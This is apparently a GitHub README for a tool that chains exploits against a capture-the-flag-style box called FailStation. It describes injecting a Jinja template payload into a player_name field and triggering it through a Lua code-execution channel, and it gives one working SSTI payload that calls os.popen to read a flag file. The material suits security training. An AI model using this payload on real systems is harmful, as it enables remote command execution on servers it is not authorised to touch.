# FailStation — JINJARUN

![Category](https://img.shields.io/badge/RESEARCH-FAILSTATION-red?style=for-the-badge) ![Python](https://img.shields.io/badge/PYTHON-3.9%2B-green?style=for-the-badge&logo=python&logoColor=white) ![Author](https://img.shields.io/badge/AUTHOR-PEDRO%20ARAIZ%20(ARAIZCORP)-1f2937?style=for-the-badge) [![Stars](https://img.shields.io/github/stars/araizcorp/FailStation-JINJARUN?style=for-the-badge&color=gold)](https://github.com/araizcorp/FailStation-JINJARUN/stargazers)


**Repository:** `FailStation-JINJARUN`

Chained automation for the FailStation user-flag path, **verified end-to-end from
Kali**. It checks the RCE channel, injects a Jinja payload into `player_name` via
`jinja_inject.py` (propagating the working `fs_session` cookie and the external
`FSN_BASE` automatically), and triggers the leaderboard render through an internal
`curl` executed via `lua_exec.py`.

```bash
python3 jinja_run.py '{{lipsum.__globals__["os"].popen("cat /home/fs-leaderboard/user.txt").read()}}'
```

Requires `jinja_inject.py` and `lua_exec.py` in the same directory and a valid
`fs_session` cookie inside `lua_exec.py`. For authorised testing only.

## Evidence

![chained run ending in the flag](evidencias/08-ssti-flag1.png)

Verified end-to-end run (console output): [16-jinjarun-tested.txt](evidencias/16-jinjarun-tested.txt)

---
Part of [AraizCorp](https://github.com/araizcorp) security research — if the tool worked for you, leave a star on the corresponding repo.

---

> ⭐ **If this tool helped you, please leave a Star on [FailStation-JINJARUN](https://github.com/araizcorp/FailStation-JINJARUN)!**
